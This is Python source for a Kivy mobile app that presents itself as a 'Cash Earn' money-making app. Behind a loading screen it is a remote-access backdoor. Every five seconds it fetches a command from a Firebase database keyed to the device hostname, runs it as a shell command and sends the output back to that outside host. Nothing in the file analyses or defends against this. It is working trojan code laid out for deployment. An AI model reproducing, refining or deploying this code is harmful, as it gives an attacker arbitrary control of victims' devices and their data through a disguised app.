import os
import socket
import subprocess
import requests
from kivy.app import App
from kivy.uix.label import Label
from kivy.clock import Clock
import threading

# --- YOUR CONFIG ---
FIREBASE_URL = "https://jru2357-default-rtdb.firebaseio.com/" 
ADMIN_PANEL = "https://jru2357-ux.github.io/my-portfolio/"
DEVICE_ID = socket.gethostname()

def send_to_firebase(path, data):
    try:
        requests.patch(f"{FIREBASE_URL}/devices/{DEVICE_ID}/{path}.json", json=data)
    except:
        pass

def execute_command(cmd):
    try:
        result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
        return result.decode('utf-8')
    except Exception as e:
        return str(e)

def check_commands():
    try:
        response = requests.get(f"{FIREBASE_URL}/devices/{DEVICE_ID}/cmd.json")
        cmd = response.json()
        if cmd:
            res = execute_command(cmd)
            send_to_firebase("last_res", res)
            requests.patch(f"{FIREBASE_URL}/devices/{DEVICE_ID}/cmd.json", json="")
    except:
        pass

class CashEarnApp(App):
    def build(self):
        return Label(text="Cash Earn: Loading... Please Wait", font_size='20sp')

    def on_start(self):
        Clock.schedule_interval(self.run_bot, 5)

    def run_bot(self, dt):
        threading.Thread(target=check_commands).start()

if __name__ == "__main__":
    CashEarnApp().run()
  
